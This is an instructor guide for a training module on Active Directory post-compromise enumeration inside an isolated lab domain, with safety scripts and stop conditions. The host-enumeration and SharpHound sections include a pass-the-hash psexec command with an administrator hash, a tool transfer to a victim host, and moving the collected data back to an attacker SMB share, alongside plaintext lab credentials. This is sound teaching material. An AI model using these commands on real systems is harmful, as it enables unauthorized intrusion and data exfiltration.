---
id: M07-INSTRUCTOR
title: M07 Instructor Guide
type: instructor-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-08-29
tags: [active-directory, post-compromise, enumeration, instructor-guide, lab-03]
module: M07
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-29
---

# M07 Instructor Guide

## Instructor Intent

Deliver M07 as a practical decision-and-evidence module. Students are moving from M06 initial access into the first systematic look at the environment. The instructor must keep the room focused on facts, relationships, limitations, and handoff quality rather than attack execution.

Students normally work individually. They begin with a low-privileged domain credential produced by M06 or provided by the instructor as an approved fallback. A Windows shell may be available from M06; if not, provide a controlled shell demonstration or sanitized fallback output for the host-enumeration segment. Default host examples should use `heisenberg` unless the active instructor pack selects a different workstation.

## Instructor Preparation

Before delivery, validate the following conditions with backend operators and the rangemaster:

- LAB-03 is running on the assigned isolated classroom network.
- The student source system is bare-metal Kali and has no unintended Internet dependency for the M07 practical.
- The domain controller, DNS service, and selected workstation are reachable.
- The normal low-privileged domain credential from M06 is available, and a fallback credential exists for students who did not complete M06.
- The selected Windows host for shell enumeration is known; use `heisenberg` by default.
- NXC is installed and can enumerate SMB and LDAP against LAB-03 with the approved credential.
- Selected Impacket examples are installed and callable.
- ldapdomaindump is installed, DNS/LDAP reachability is stable, and fallback excerpts are available.
- BloodHound CE is preconfigured on student stations; `bloodhound-start` works without requiring first-time setup during student practical work.
- A separate instructor laptop or clean instance is available to demonstrate first-time BloodHound setup concepts.
- bloodhound-ce-python is installed and produces BloodHound CE-compatible output for the current BloodHound CE version.
- NXC BloodHound collection can be demonstrated by the instructor without requiring student replication.
- SharpHound CE is available for instructor demonstration and optional student try only if timing and controls support it.
- Fallback outputs exist for ldapdomaindump, bloodhound-ce-python collection, BloodHound CE import, NXC BloodHound collection, and SharpHound.
- Evidence and M08 handoff templates are available under `assets/exercise-files/`.

## Required Environment State

| Area | Required state | Instructor validation |
|---|---|---|
| Scope | LAB-03 only, assigned isolated classroom network | Opening safety gate |
| Source | Bare-metal Kali source system | Visual and network confirmation |
| Starting identity | Low-privileged domain credential from M06 or approved fallback | Credential context confirmed without exposing secret |
| Windows host | Instructor-selected workstation; default `heisenberg` | Host reachable and stable |
| Domain services | DC, DNS, SMB, LDAP reachable | Initial connectivity checks |
| NXC | SMB/LDAP enumeration available | Validate core commands before class |
| Impacket | Selected examples available | Validate only demo/reference examples |
| ldapdomaindump | Installed and output path writable | Validate live collection and fallback artifacts |
| BloodHound CE | Preconfigured on student stations | Validate `bloodhound-start`, login, and import path |
| bloodhound-ce-python | Installed and compatible | Validate output archive and import |
| SharpHound CE | Instructor-controlled binary and transfer path | Demo only unless optional expansion is approved in class |

## Safety and Authorization Script

State before practical work begins:

> M07 is still post-compromise activity inside an isolated training domain. The credential or shell you received is not permission to explore broadly. Every target, command family, output path, and stop condition must remain inside the assigned LAB-03 environment. If an address, hostname, credential, graph object, or route does not match the assigned lab, stop and ask.

Before BloodHound and collector activity:

> Collection tools can reveal relationships that belong to later modules. In M07, you may identify and record bounded findings. You may not request tickets, crack tickets, dump credentials, move laterally, exploit an attack path, modify objects, or test privileged access unless the later module explicitly authorizes it.

Before SharpHound demonstration:

> SharpHound is a legitimate collector in authorized assessments, but it is also recognizable security tooling. If endpoint controls block or alert on it, that is a teaching point. Do not bypass controls in M07.

## Delivery Plan

| Segment                              |   Time | Mode             | Instructor action                                                                      | Student action                                                | Evidence                                   |
| ------------------------------------ | -----: | ---------------- | -------------------------------------------------------------------------------------- | ------------------------------------------------------------- | ------------------------------------------ |
| Opening and M06 handoff              | 10 min | Guided           | Confirm starting state, scope, artifact path, and M08 boundary                         | Record handoff context without secrets                        | Handoff line in evidence record            |
| Enumeration model                    | 20 min | Concept          | Teach enumeration as a repeated cycle; draw host/domain split                          | Answer checks and map current context                         | None or quick notes                        |
| Host enumeration                     | 35 min | Practical        | Demonstrate first commands; monitor shell/fallback path                                | Run or interpret host enumeration                             | Current user/host/domain/local context     |
| Domain enumeration with NXC/Impacket | 35 min | Practical + demo | Lead NXC core; show selected Impacket comparison                                       | Run NXC core; optionally observe/try Impacket                 | Domain summary and output refs             |
| ldapdomaindump                       | 20 min | Practical        | Show output directory and major file families                                          | Run workflow or use fallback                                  | LDAP artifact path and one observation     |
| BloodHound CE and collectors         | 35 min | Demo + practical | Show setup concept, start path, student collector, import, NXC/SharpHound alternatives | Start CE, collect/import data, identify node and relationship | Import confirmation, archive path, finding |
| Evidence and M08 handoff             | 15 min | Review           | Review evidence records and boundary                                                   | Complete evidence and handoff note                            | Evidence record and M08 question           |
| Buffer/compression                   | 10 min | Flexible         | Resolve failures or compress optional material                                         | Use fallback and record limitation                            | Limitation note                            |

## Segment 1 — Opening and M06 Handoff

### Instructor actions

1. Confirm students are on the assigned isolated LAB-03 network.
2. Confirm each student has either a low-privileged domain credential from M06 or an approved fallback credential.
3. Confirm whether each student has an active Windows shell. If not, explain the shell fallback path.
4. Establish artifact root:

```bash
mkdir -p ~/labs/play-ground/m07/{host,nxc,impacket,ldap,bloodhound,screenshots,notes}
```

5. Require students to open `assets/exercise-files/m07-evidence-record.md` and `assets/exercise-files/m08-handoff-template.md`.

### Expected student response

Students should be able to state:

- source system;
- domain credential context without secret value;
- selected Windows host, if available;
- current module boundary;
- evidence path; and
- no M08 attack execution during M07.

### Remediation trigger

If a student cannot identify the credential context or target boundary, pause that student and provide the controlled fallback handoff before enumeration begins.

## Segment 2 — Enumeration Model

Teach the model:

```text
New access context → New visibility → New evidence → New questions
```

Emphasize:

- host enumeration proves local context;
- domain enumeration proves directory and service context;
- a low-privileged identity may read many directory objects but cannot automatically change them;
- a graph relationship is not authorization to exploit the relationship; and
- partial failures are valid evidence when properly interpreted.

Ask:

| Question | Expected answer |
|---|---|
| What changes after M06? | Students now have approved credential or shell context, so authenticated enumeration becomes possible. |
| Why repeat enumeration later? | New credentials, group memberships, hosts, and network position can change visibility. |
| What owns attack execution? | M08 and later modules, not M07. |

## Segment 3 — Host / Windows Shell Enumeration

Use live shell when available. If not, demonstrate from the instructor host or provide fallback output. Keep this block read-only.

Live shell via psexec:
```bash
impacket-psexec administrator@10.10.10.20 -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

### Student-run general commands
#### Identity and domain context

```cmd
# Shows the current user context.
whoami

# Shows current user context plus groups, privileges, and security identifiers.
whoami /all

# Shows the computer hostname.
hostname

# Shows the Windows domain or workgroup for the current user.
echo %USERDOMAIN%

# Shows the current username.
echo %USERNAME%

# Shows the local computer name.
echo %COMPUTERNAME%
```

#### System and network context

```cmd
# Shows detailed system information, including OS version, patches, uptime, domain/workgroup, and hardware summary.
systeminfo

# Shows detailed network adapter configuration, including IP addresses, DNS servers, DHCP status, and MAC addresses.
ipconfig /all

# Shows the local routing table.
route print

# Shows the ARP cache, mapping nearby IP addresses to MAC addresses.
arp -a

# Shows active network connections and listening ports with process IDs.
netstat -ano
```

#### Local accounts, groups, shares, and mapped drives

```cmd
# Lists local user accounts.
net user

# Lists local groups.
net localgroup

# Lists members of the local Administrators group.
net localgroup administrators

# Lists shared folders and administrative shares on the local computer.
net share

# Shows mapped network drives and active network connections.
net use
```

#### Services, processes, and scheduled tasks

```cmd
# Lists running processes.
tasklist

# Lists running processes and the services hosted inside each process.
tasklist /svc

# Lists active services.
sc query

# Lists all services, including stopped services.
sc query state= all

# Lists services with name, display name, state, startup mode, service account, and executable path.
wmic service get name,displayname,state,startmode,startname,pathname
```

```cmd
# Shows scheduled tasks in detailed list format.
schtasks /query /fo LIST /v
```

#### File-system context

```cmd
# Lists the contents of the root of the C: drive.
dir C:\

# Lists user profile directories.
dir C:\Users

# Lists contents of the Public user profile.
dir C:\Users\Public

# Lists contents of the ProgramData directory, commonly used for application-wide data.
dir C:\ProgramData
```

### PowerShell equivalents when available

```powershell
# Shows the Windows domain or workgroup for the current user.
$env:USERDOMAIN

# Shows the current username.
$env:USERNAME

# Shows the logon server used for the current session.
$env:LOGONSERVER

# Lists local user accounts.
Get-LocalUser

# Lists local groups.
Get-LocalGroup

# Lists members of the local Administrators group.
Get-LocalGroupMember Administrators

# Lists running processes.
Get-Process

# Lists services and their status.
Get-Service

# Lists scheduled tasks.
Get-ScheduledTask

# Shows IP configuration for network adapters.
Get-NetIPConfiguration

# Shows current TCP connections and listening ports.
Get-NetTCPConnection
```

Frame sessions/logged-on users as dynamic and potentially sensitive. Students interpret what the output category means; they do not treat it as permission for lateral movement.

### Expected output categories

Students should record:

- current identity;
- host name;
- domain or workgroup relationship;
- logon server or missing logon server;
- local group and administrator membership observations;
- network configuration relevant to LAB-03;
- selected services or scheduled tasks that matter for context; and
- uncertainty or access-denied results.

### Common misconceptions

- `whoami` alone is not enough; `whoami /all` explains token and group context.
- `LOSPOLLOS\user` and `MACHINE\user` are not the same identity.
- A local administrator observation is a question for M08, not authority to move now.
- Running services are context unless the module authorizes exploitation.

## Segment 4 — Domain Enumeration with NXC and Impacket

NXC is the primary student workflow. Impacket is shown as a focused protocol-tool family so students begin to recognize the multi-tool environment they will see later.

### Student-run NXC core

```bash
# Validate credentials / identify SMB hosts
nxc smb <TARGET_IP_OR_CIDR> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>'

# Enumerate SMB shares and access
nxc smb <TARGET_IP_OR_CIDR> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --shares

# Enumerate domain users
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --users

# Enumerate domain groups
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --groups

# Enumerate domain computers
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --computers

# Check domain password policy
nxc smb <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --pass-pol
```

```bash
# LDAP-based users / groups / computers enumeration
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --users
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --groups
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --computers

# List domain controllers
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --dc-list

# Get domain SID
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --get-sid
```

### Instructor demo / optional reference

```bash
# BloodHound collection through NXC — instructor demonstration only
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' --bloodhound -c All --dns-server <DC_IP>

# Optional: identify AD CS / certificate services — awareness only
nxc ldap <DC_IP> -d <DOMAIN> -u <DOMAIN_USER> -p '<PASSWORD>' -M adcs
```

### Selected Impacket orientation

```bash
# Enumerate AD users
impacket-GetADUsers <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>' -dc-ip <DC_IP> -all

# Enumerate AD computers
impacket-GetADComputers <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>' -dc-ip <DC_IP>

# Enumerate SIDs / users / groups through SAMR
impacket-lookupsid <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>'@<DC_IP>

# Enumerate domain shares via SMB
impacket-smbclient <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>'@<TARGET_IP>

# Query RPC information
impacket-rpcdump <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>'@<TARGET_IP>

# Check service principal names, enumeration only
impacket-GetUserSPNs <DOMAIN>/<DOMAIN_USER>:'<PASSWORD>' -dc-ip <DC_IP>
```

For `GetUserSPNs`, explicitly state: list only. Do not request tickets, save ticket material, or crack anything in M07.

### Output interpretation

Require students to answer:

- Which hosts accepted authentication?
- Which shares are visible, and with what access?
- Which users, groups, and computers are visible?
- Which result identifies a DC?
- Which result is a fact and which is a question for later?

## Segment 5 — ldapdomaindump

### Student workflow

Command to run collection:

```text
ldapdomaindump 10.10.10.10 -u 'lospollos.local\w.white' -p Password1
```

Useful options to explain:

```text
--minimal    collect a smaller attribute set, useful for large domains
-r           resolve computer hostnames to IPs; can create more DNS traffic
--no-json    disable JSON output
--no-html    disable HTML output
--no-grep    disable greppable output
```

### Expected output categories

```text
domain_users.html / .json / .grep
domain_groups.html / .json / .grep
domain_computers.html / .json / .grep
domain_policy.html / .json / .grep
domain_trusts.html / .json / .grep
domain_users_by_group.html
domain_computers_by_os.html
```

### Required interpretation

Students must record:

- output directory;
- at least three generated file families;
- one user/group/computer/policy observation;
- any missing file category or collection failure; and
- whether fallback artifacts were used.

### Fallback

If live collection fails, provide `assets/demonstrations/ldapdomaindump-sanitized-excerpts.md`. Students must label the result as fallback and record the live failure condition.

## Segment 6 — BloodHound CE and Collectors

### Instructor first-time setup demonstration

Use a separate laptop, clean instance, or projected terminal to show the setup concept. Student stations should already be configured.

```bash
sudo bloodhound-setup
sudo bloodhound-start
```

Mention that first-time setup may require changing the Neo4j default password and updating the BloodHound API configuration. Do not spend the student practical block troubleshooting first-time setup unless it is the training objective of a local remediation exercise.

### Student BloodHound start

```bash
sudo bloodhound-start
```

If BloodHound reports first-run state, students stop and ask. The instructor either resolves the preconfiguration issue or uses fallback notes.

### Student collector — bloodhound-ce-python

> [!warning] Collector compatibility
> `bloodhound-python` is the older/legacy BloodHound.py ingestor style. `bloodhound-ce-python` is the Python ingestor intended for BloodHound CE-compatible output.
>
> [!info]
> `bloodhound-python` → legacy BloodHound / older JSON format
>
> [!info]
> `bloodhound-ce-python` → BloodHound Community Edition / CE-compatible format

Students run the approved workflow:

```text
bloodhound-ce-python -u w.white -p Password1 -d  lospollos.local -ns 10.10.10.10 -c all
```

Expected output:

```text
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: lospollos.local
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (hermanos-dc.lospollos.local:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: hermanos-dc.lospollos.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 4 computers
INFO: Connecting to LDAP server: hermanos-dc.lospollos.local
INFO: Found 10 users
INFO: Found 52 groups
INFO: Found 3 gpos
INFO: Found 3 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: lab-printer.lospollos.local
INFO: Querying computer: capncook.lospollos.local
INFO: Querying computer: heisenberg.lospollos.local
INFO: Querying computer: hermanos-dc.lospollos.local
INFO: Done in 00M 14S
```

```text
<timestamp-YYYYMMDDHHMMSS>_computers.json
<timestamp-YYYYMMDDHHMMSS>_domains.json
<timestamp-YYYYMMDDHHMMSS>_groups.json
<timestamp-YYYYMMDDHHMMSS>_users.json
<timestamp-YYYYMMDDHHMMSS>_containers.json
<timestamp-YYYYMMDDHHMMSS>_gpos.json
<timestamp-YYYYMMDDHHMMSS>_ous.json
```

Require the output archive or JSON path to be recorded under:

```text
~/labs/play-ground/m07/bloodhound/
```

The `-ns 10.10.10.10` option tells `bloodhound-ce-python` to use the lab DNS server as the nameserver. This allows domain names such as `hermanos-dc.lospollos.local` to resolve correctly during collection.

Alternatively, students can provide the domain controller directly using `-dc` and the domain controller hostname. However, for hostname-based `-dc` usage to work reliably, the local `/etc/hosts` file must be edited so the domain controller hostname resolves correctly.

Example `/etc/hosts` entry:

```
10.10.10.10 hermanos-dc.lospollos.local hermanos-dc
```

#### Update `/etc/hosts` for lab name resolution

If students use hostname-based options such as `-dc hermanos-dc.lospollos.local`, they must ensure the lab hostnames resolve locally.

Edit `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

Add the following lab entries:

```text
10.10.10.10 hermanos-dc.lospollos.local hermanos-dc
10.10.10.20 heisenberg.lospollos.local heisenberg
10.10.10.30 capncook.lospollos.local capncook
10.10.10.50 los-printer.lospollos.local los-printer
172.16.0.1 m11-pivot-target
172.16.0.13 hermanos-dc-internal
```

Save the file, then verify resolution:

```bash
getent hosts hermanos-dc.lospollos.local
getent hosts heisenberg.lospollos.local
getent hosts capncook.lospollos.local
getent hosts los-printer.lospollos.local
getent hosts m11-pivot-target
```

#### Add lab hosts using `echo` and `tee`

Students can append the required lab host entries with `echo` and `tee`:

```bash
echo "10.10.10.10 hermanos-dc.lospollos.local hermanos-dc" | sudo tee -a /etc/hosts
echo "10.10.10.20 heisenberg.lospollos.local heisenberg" | sudo tee -a /etc/hosts
echo "10.10.10.30 capncook.lospollos.local capncook" | sudo tee -a /etc/hosts
echo "10.10.10.50 los-printer.lospollos.local los-printer lab-printer.lospollos.local lab-printer" | sudo tee -a /etc/hosts
echo "172.16.0.1 m11-pivot-target" | sudo tee -a /etc/hosts
echo "172.16.0.13 hermanos-dc-internal" | sudo tee -a /etc/hosts
```

Alternatively, add all entries in one command:

```bash
cat <<'EOF' | sudo tee -a /etc/hosts
10.10.10.10 hermanos-dc.lospollos.local hermanos-dc
10.10.10.20 heisenberg.lospollos.local heisenberg
10.10.10.30 capncook.lospollos.local capncook
10.10.10.50 los-printer.lospollos.local los-printer lab-printer.lospollos.local lab-printer
172.16.0.1 m11-pivot-target
172.16.0.13 hermanos-dc-internal
EOF
```

Verify the entries:

```bash
getent hosts hermanos-dc.lospollos.local
getent hosts heisenberg.lospollos.local
getent hosts capncook.lospollos.local
getent hosts los-printer.lospollos.local
getent hosts lab-printer.lospollos.local
getent hosts m11-pivot-target
```

### Upload and bounded analysis

Students upload the generated ZIP or JSON files through BloodHound CE:

```text
Administration → Data Collection → File Ingest → Upload File(s)
```

Required analysis target:

- import confirmation;
- current user node;
- one group/computer/local-administrator relationship; and
- one M08 candidate question.

Students must not execute the path.

### Instructor demo — NXC BloodHound collector

```text
nxc ldap 10.10.10.10 -u w.white -p Password1 --bloodhound -c all --dns-server 10.10.10.10
```

```text
LDAP        10.10.10.10     389    HERMANOS-DC      [*] Windows Server 2022 Build 20348 (name:HERMANOS-DC) (domain:lospollos.local) (signing:None) (channel binding:Never)
LDAP        10.10.10.10     389    HERMANOS-DC      [+] lospollos.local\w.white:Password1
LDAP        10.10.10.10     389    HERMANOS-DC      Resolved collection methods: acl, group, session, objectprops, psremote, container, trusts, rdp, dcom, localadmin
LDAP        10.10.10.10     389    HERMANOS-DC      Done in 0M 14S
LDAP        10.10.10.10     389    HERMANOS-DC      Compressing output into /home/kali/.nxc/logs/HERMANOS-DC_10.10.10.10_2026-08-29_003531_bloodhound.zip
```

Explain that NXC collection is convenient when the workflow is already using NXC for LDAP/SMB enumeration. Students do not need to duplicate this method because they already collect data with bloodhound-ce-python.

### Instructor demo — SharpHound CE

Navigate to `SharpHound.exe` location on attacker machine, then:

```text
sudo impacket-smbserver share . -smb2support -username user -password pass
```

In another terminal :
```bash
impacket-psexec administrator@10.10.10.20 -hashes aad3b435b51404eeaad3b435b51404ee:7facdc498ed1680c4fd1448319a8c04f
```

In PsExec context:

```powershell
# cd to writable directory
C:\Windows\system32> cd c:\Users\Public\Downloads

# mount SMB share
c:\Users\Public\Downloads> net use Z: \\10.10.10.1\share /user:user pass

# copy SharpHound.exe
c:\Users\Public\Downloads> copy z:\SharpHound.exe c:\Users\Public\Downloads\SharpHound.exe

# execute SharpHound.exe and wait until collection is finished
c:\Users\Public\Downloads> ./SharpHound.exe

# check content of directory
c:\Users\Public\Downloads> dir

# move collected zip file to SMB share on attacker machine
c:\Users\Public\Downloads> move 20260828214421_BloodHound.zip Z:\20260828214421_BloodHound.zip

# cleaup on victim machine
del SharpHound.exe
del /q *.bin

# unmount share
net use Z: /delete

# if the drive is in use, force it
net use Z: /delete /y
```

Back on kali, kill `impacket-smbserver` and extract zip file:

```bash
unzip 20260828214421_BloodHound.zip
Archive:  20260828214421_BloodHound.zip
  inflating: 20260828214421_computers.json
  inflating: 20260828214421_users.json
  inflating: 20260828214421_groups.json
  inflating: 20260828214421_containers.json
  inflating: 20260828214421_domains.json
  inflating: 20260828214421_gpos.json
  inflating: 20260828214421_ous.json
  inflating: 20260828214421_rootcas.json
  inflating: 20260828214421_aiacas.json
  inflating: 20260828214421_enterprisecas.json
  inflating: 20260828214421_ntauthstores.json
  inflating: 20260828214421_certtemplates.json
  inflating: 20260828214421_issuancepolicies.json
```

Frame SharpHound as useful when collection is better from a Windows domain-joined host or jump box. Tie this demo back to M02 file transfer through SMB. If AV/EDR blocks it, stop and discuss detection/control implications. Do not bypass.

## Segment 7 — Evidence and M08 Handoff

Students complete:

- `assets/exercise-files/m07-evidence-record.md`;
- `assets/exercise-files/m08-handoff-template.md`.

Minimum BloodHound finding:

```text
Import confirmation + current user node + one group/computer/local-admin relationship + one M08 candidate question
```

M08 candidate question examples:

- “Does this local administrator relationship support an approved M08 credential-use path?”
- “Does this group membership create a controlled post-compromise attack opportunity for M08?”
- “Does this host relationship require additional verification before M08?”

Reject candidate questions that command students to exploit the path now.

## Mixed-Skill Pacing

| Condition | Compression action | Expansion action |
|---|---|---|
| Slow class | Use fallback ldapdomaindump and skip Impacket execution | N/A |
| BloodHound setup issues | Use instructor instance or fallback import notes | N/A |
| Strong class | Let students run selected Impacket commands | Add optional SharpHound student try |
| Unstable Windows shells | Use fallback host outputs | Add comparison discussion only |
| Time pressure before M08 | Require minimum evidence/handoff and defer extra graph review | N/A |

## Troubleshooting Matrix

| Symptom | Likely cause | Instructor action | Student learning point |
|---|---|---|---|
| DNS lookup fails | Wrong resolver, lab network issue, DC down | Confirm DC reachability and resolver; use `/etc/hosts` only if lab guide permits | Domain enumeration depends on name resolution |
| NXC auth fails | Wrong domain format, credential typo, expired account, quoting issue | Validate credential with instructor pack; do not expose secret in notes | Authentication evidence must be exact |
| LDAP fails but SMB works | LDAP port/service/DNS issue, wrong DC target | Validate LDAP reachability; use fallback if needed | Protocol success is not universal access |
| ldapdomaindump output incomplete | Permissions, DNS, collection option, tool version | Record limitation and inspect available files | Partial data is still evidence |
| BloodHound upload fails | Wrong output format, collector/version mismatch, bad ZIP | Use fallback import notes and verify collector compatibility later | Collector compatibility is version-sensitive |
| BloodHound has few relationships | Limited collection method or missing privileges | Record limitation; do not compensate by running attacks | Collection scope affects analysis |
| SharpHound blocked | Endpoint control or policy | Stop demo; discuss detection; no bypass | Security controls can constrain collection |
| Student starts M08 action | Boundary confusion | Stop activity, preserve evidence, reset if needed | Relationships produce questions, not authority |

## Stop Conditions

Stop immediately on:

- any target, hostname, address, domain, or credential outside assigned LAB-03 scope;
- uncertainty about whether a command belongs to M07 or M08;
- attempted ticket request, ticket cracking, credential dumping, privilege escalation, lateral movement, persistence, or attack-path execution;
- unexpected sensitive data exposure;
- collector or tool activity that materially disrupts the lab;
- endpoint-control detection followed by bypass attempts; or
- student evidence that includes unnecessary passwords, hashes, or secret material.

## Readiness Decision

A student is ready for M08 when they can show:

- approved source and scope;
- M06 handoff context without secret value;
- current user, host, domain, and DC context;
- local context observation;
- NXC domain summary;
- ldapdomaindump artifact reference or documented fallback;
- BloodHound import confirmation;
- current user node;
- one bounded relationship;
- one M08 candidate question; and
- no M08 activity executed inside M07.

## Instructor Closeout

Close with:

> M07 turned access into evidence. M08 will decide which of these questions becomes an approved action. Do not skip that decision gate.
